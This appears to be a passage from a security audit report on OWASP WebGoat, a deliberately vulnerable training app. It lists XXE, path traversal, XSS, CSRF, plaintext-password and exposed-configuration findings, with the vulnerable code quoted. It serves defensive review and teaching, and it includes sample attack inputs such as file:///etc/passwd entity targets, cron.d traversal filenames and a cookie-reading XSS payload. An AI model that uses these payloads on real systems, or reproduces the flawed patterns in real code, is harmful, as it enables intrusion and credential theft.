- **Explanation**: The `addComment` endpoint accepts arbitrary XML from the request body and passes it to `comments.parseXml()` with the second parameter set to `false`. This parameter likely disables secure XML processing (e.g., disabling external entity resolution). An attacker can craft an XML payload containing an external entity that references local files (e.g., `file:///etc/passwd`) or performs SSRF via `http://` URLs. Since the application writes a secret file to a predictable location (`webGoatHomeDirectory/XXE/{username}/secret.txt`), an attacker can use blind XXE to exfiltrate the file contents via an out-of-band channel (e.g., a malicious DTD hosted on WebWolf). The endpoint then checks if the comment text matches the secret file contents, allowing the attacker to complete the challenge and potentially read arbitrary files from the server. This is a deliberate lesson vulnerability, but it remains a real XXE flaw exploitable in the application context.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) Injection via insecure XML parser configuration
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
protected Comment parseXml(String xml, boolean securityEnabled)
    throws XMLStreamException, JAXBException {
  var jc = JAXBContext.newInstance(Comment.class);
  var xif = XMLInputFactory.newInstance();

  // TODO fix me disabled for now.
  if (securityEnabled) {
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
    xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
  }

  var xsr = xif.createXMLStreamReader(new StringReader(xml));

  var unmarshaller = jc.createUnmarshaller();
  return (Comment) unmarshaller.unmarshal(xsr);
}
```
- **Explanation**: The XML parser (`XMLInputFactory`) is created without secure processing enabled by default. The security hardening properties (`ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA`) are only set when the `securityEnabled` parameter is `true`. When `securityEnabled` is `false` (as indicated by the "TODO fix me disabled for now" comment), the parser remains vulnerable to XXE attacks. An attacker can submit XML containing an external entity that references local files (e.g., `file:///etc/passwd`), internal network resources, or perform SSRF. Since this method is used to parse user-supplied XML comments, an attacker can exploit this to read arbitrary files from the server, access internal services, or cause denial of service via entity expansion. The vulnerability is particularly dangerous because the default configuration is insecure, and the security flag may not always be set to `true` by callers.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
    try {
        Comment comment = comments.parseXml(commentStr, false);
        comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts XML content when the `Content-Type` header contains `application/xml` and passes the raw request body to `comments.parseXml(commentStr, false)`. The second parameter `false` likely disables secure XML processing (e.g., disabling external entity resolution). An attacker can send a crafted XML payload with an external entity that references local files (e.g., `file:///etc/passwd`), internal network resources, or perform SSRF. The parsed comment content is then stored and reflected in the response, allowing the attacker to exfiltrate sensitive file contents or probe internal systems. This is a classic XXE vulnerability that can lead to local file disclosure, SSRF, or denial of service.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The `createNewComment` endpoint accepts arbitrary XML from the user via `@RequestBody String commentStr` and passes it to `comments.parseXml(commentStr, false)` with the second parameter `false`, which likely disables secure XML processing (e.g., disabling external entity resolution). An attacker can submit a crafted XML payload containing an external entity that references local files (e.g., `file:///etc/passwd`) or performs SSRF via `http://` URLs. The parsed content is then stored and reflected in the response, allowing an attacker to read sensitive files from the server or probe internal network resources. This is a classic XXE vulnerability that can lead to information disclosure, SSRF, or denial of service.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal via Unvalidated Filename in File Upload
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The `multipartFile.getOriginalFilename()` is used directly to construct the destination path without any sanitization or validation. An attacker can upload a file with a filename containing path traversal sequences (e.g., `../../etc/cron.d/malicious` or `..\\..\\windows\\system32\\evil.exe`). This allows writing files to arbitrary locations on the server filesystem outside the intended user directory. The impact is critical: an attacker could overwrite system files, plant web shells, or modify application configuration, potentially leading to remote code execution or complete system compromise. The `Files.deleteIfExists()` call also enables arbitrary file deletion if the attacker knows the target path.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [HIGH] Path Traversal via Static Resource Handler
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The resource handler maps `/files/**` to a file system location constructed from the `webwolf.fileserver.location` property. While Spring's `ResourceHandler` does normalize `..` sequences by default, the handler is exposed without any authentication or authorization checks (only a `UserInterceptor` is registered, which may not enforce access control on static resources). If an attacker can access the `/files/` endpoint, they may be able to traverse directories if the configured `fileLocation` is not properly restricted, or if the application runs with a permissive configuration. More critically, the handler exposes all files under the configured directory without any access control, potentially allowing unauthorized access to sensitive files stored in that location. The lack of explicit security constraints on this static resource handler makes it a potential vector for unauthorized file disclosure.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Use of insecure NoOp password encoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85-87`
- **CWE**: CWE-261 (Weak Password Requirements) / CWE-328 (Reversible One-Way Hash)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: The `NoOpPasswordEncoder` performs no password hashing whatsoever — passwords are stored and compared in plaintext. Any attacker with access to the database (e.g., via SQL injection, backup theft, or insider access) can read all user credentials directly. Additionally, if passwords are transmitted or logged, they are exposed in cleartext. This is a critical security misconfiguration for any authentication system. The fix is to use a strong adaptive hashing algorithm like BCrypt, PBKDF2, or Argon2.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application. This allows an attacker to craft malicious web pages that, when visited by an authenticated user, can trigger state-changing requests (e.g., file uploads, password resets, or other POST endpoints) without the user's consent. Since the application permits unauthenticated POST to `/files` and `/requests`, and authenticated users can perform sensitive actions, this significantly increases the risk of CSRF attacks. The impact is unauthorized actions performed on behalf of a victim user.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Information Disclosure via Actuator Endpoints
- **File**: `src/main/resources/application-webgoat.properties:80-82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: The Spring Boot Actuator `env` and `configprops` endpoints are exposed over HTTP. These endpoints can reveal sensitive configuration details, including environment variables, system properties, and application configuration. An attacker can access `/actuator/env` to retrieve environment variables (potentially including secrets like `WEBGOAT_OAUTH_CLIENTSECRET`), and `/actuator/configprops` to view application configuration. Additionally, `management.endpoint.health.show-details=always` exposes detailed health information including database connection details. This information disclosure can aid in further attacks or directly leak credentials.

### [MEDIUM] Hardcoded Default SSL Keystore Password
- **File**: `src/main/resources/application-webgoat.properties:12-16`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: The default SSL keystore password is hardcoded as "password" and the keystore is bundled with the application (`classpath:goatkeystore.pkcs12`). If SSL is enabled without overriding the password via environment variable, an attacker who obtains the keystore file (which is part of the application distribution) can decrypt the private key, potentially enabling man-in-the-middle attacks or impersonation of the server.

### [MEDIUM] Insecure Default Bind Address
- **File**: `src/main/resources/application-webgoat.properties:6-7`
- **CWE**: CWE-1188 (Insecure Default Initialization of Resource)
- **Evidence**:
```
server.address=${WEBGOAT_HOST:127.0.0.1}
webgoat.host=${WEBGOAT_HOST:127.0.0.1}
```
- **Explanation**: The default bind address is `127.0.0.1` (localhost only), which is secure by default. However, the configuration allows overriding via `WEBGOAT_HOST` environment variable. If deployed in a container or cloud environment where `WEBGOAT_HOST` is set to `0.0.0.0` (as mentioned in the comments), the application would be exposed to the network. While this is a configuration choice, the default being localhost is acceptable. This is noted as a potential risk if operators misunderstand the configuration, but the default is secure.

### [LOW] Stack Trace Exposure in Error Responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: The application is configured to always include stack traces in error responses. This can reveal internal implementation details, class names, file paths, and potentially sensitive information about the application's structure and dependencies. An attacker can use this information to identify vulnerable components or craft more targeted attacks.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password `bm5nhSkxCXZkKRy4` is hardcoded in client-side JavaScript, which is fully accessible to any user who views the page source or downloads the file. An attacker can extract this credential and use it to authenticate as the user `Jerry` (or any user passed to the `login()` function) against the `JWT/refresh/login` endpoint, potentially gaining unauthorized access to the application and its JWT tokens. This is a direct credential disclosure vulnerability.

### [MEDIUM] Sensitive tokens stored in localStorage (XSS-exfiltratable)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922 (Insecure Storage of Sensitive Information)
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: JWT access and refresh tokens are stored in browser `localStorage`, which is accessible to any JavaScript running on the page. If the application has any XSS vulnerability (or a malicious browser extension), an attacker can trivially steal these tokens via `localStorage.getItem('access_token')` and `localStorage.getItem('refresh_token')`. This enables session hijacking and account takeover. Tokens should be stored in memory or secure, HttpOnly cookies instead.

### [MEDIUM] Broken refresh token flow (undefined variables and incorrect key)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:27-42`
- **CWE**: CWE-252 (Unchecked Return Value) / CWE-754 (Improper Check for Unusual Conditions)
- **Evidence**:
```javascript
function newToken() {
    localStorage.getItem('refreshToken');  // wrong key, no assignment
    $.ajax({
        headers: {
            'Authorization': 'Bearer ' + localStorage.getItem('access_token')
        },
        type: 'POST',
        url: 'JWT/refresh/newToken',
        data: JSON.stringify({refresh_token: localStorage.getItem('refresh_token')})
    }).success(
        function () {
            localStorage.setItem('access_token', apiToken);   // apiToken undefined
            localStorage.setItem('refresh_token', refreshToken); // refreshToken undefined
        }
    )
}
```
- **Explanation**: The `newToken()` function has multiple flaws: (1) it calls `localStorage.getItem('refreshToken')` with the wrong key (should be `refresh_token`), so the value is discarded; (2) it assigns `apiToken` and `refreshToken` which are undefined variables, so the tokens are overwritten with `undefined`; (3) the refresh token is sent in the request body while the access token is in the header, which may not match the server's expected flow. An attacker who can trigger this function (or who observes the network traffic) may cause token corruption, leading to authentication failures or potential token confusion. More critically, if the server relies on the refresh token in the body, the wrong key usage could cause the refresh to fail, but the undefined assignment could also break the session entirely. This is a functional security flaw that can lead to authentication bypass or denial of service for the user session.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] Stored/Reflected XSS via unsanitized HTML injection in feedback and output rendering
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```javascript
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The `renderFeedback` and `renderOutput` functions directly inject server-controlled data (`data.feedback` and `data.output`) into the DOM using `.html()`. The `removeSlashesFromJSON` function only strips backslashes and does not sanitize HTML. If an attacker can control the server response (e.g., via a malicious lesson assignment, stored XSS in a lesson, or a compromised server endpoint), they can inject arbitrary HTML/JavaScript that executes in the context of the victim's browser. This is a classic stored/reflected XSS vulnerability. The `polyglot.t()` call does not provide HTML escaping. An attacker could inject `<img src=x onerror=alert(document.cookie)>` or similar payloads.

### [MEDIUM] DOM-based XSS via `showTestParam` function
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:215-217`
- **CWE**: CWE-79
- **Evidence**:
```javascript
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: The `showTestParam` function directly concatenates the `param` argument into an HTML string and injects it via `.html()`. If this function is ever called with user-controlled input (e.g., from a URL parameter, hash fragment, or other untrusted source), it would result in DOM-based XSS. While this appears to be a testing utility, it is exposed as a public method on the view and could be invoked by other code or event handlers with attacker-controlled data.

### [LOW] Potential prototype pollution / unsafe function invocation via `webgoat.customjs`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:86-95`
- **CWE**: CWE-94
- **Evidence**:
```javascript
var prepareDataFunctionName = $(curForm).attr('prepareData');
var callbackFunctionName = $(curForm).attr('callback');
var submitData = (typeof webgoat.customjs[prepareDataFunctionName] === 'function') ? webgoat.customjs[prepareDataFunctionName]() : $(curForm).serialize();
var additionalHeadersFunctionName = $(curForm).attr('additionalHeaders');
var additionalHeaders = (typeof webgoat.customjs[additionalHeadersFunctionName] === 'function') ? webgoat.customjs[additionalHeadersFunctionName]() : function () {};
var successCallBackFunctionName = $(curForm).attr('successCallback');
var failureCallbackFunctionName = $(curForm).attr('failureCallback');
var informationalCallbackFunctionName = $(curForm).attr('informationalCallback');
var callbackFunction = (typeof webgoat.customjs[callbackFunctionName] === 'function') ? webgoat.customjs[callbackFunctionName] : function () {};
```
- **Explanation**: The code dynamically invokes functions from the global `webgoat.customjs` object based on HTML attributes (`prepareData`, `callback`, `additionalHeaders`, `successCallback`, `failureCallback`, `informationalCallback`). If an attacker can inject or modify HTML form attributes (e.g., via stored XSS or a compromised lesson page), they could specify arbitrary function names. While the code checks `typeof === 'function'`, an attacker could potentially invoke sensitive functions if they exist in the `webgoat.customjs` namespace. More critically, if `webgoat.customjs` is not properly initialized or can be polluted (e.g., via prototype pollution), this could lead to arbitrary code execution. The impact is limited by the need for attacker control over form attributes, but it represents an unsafe dynamic code execution pattern.
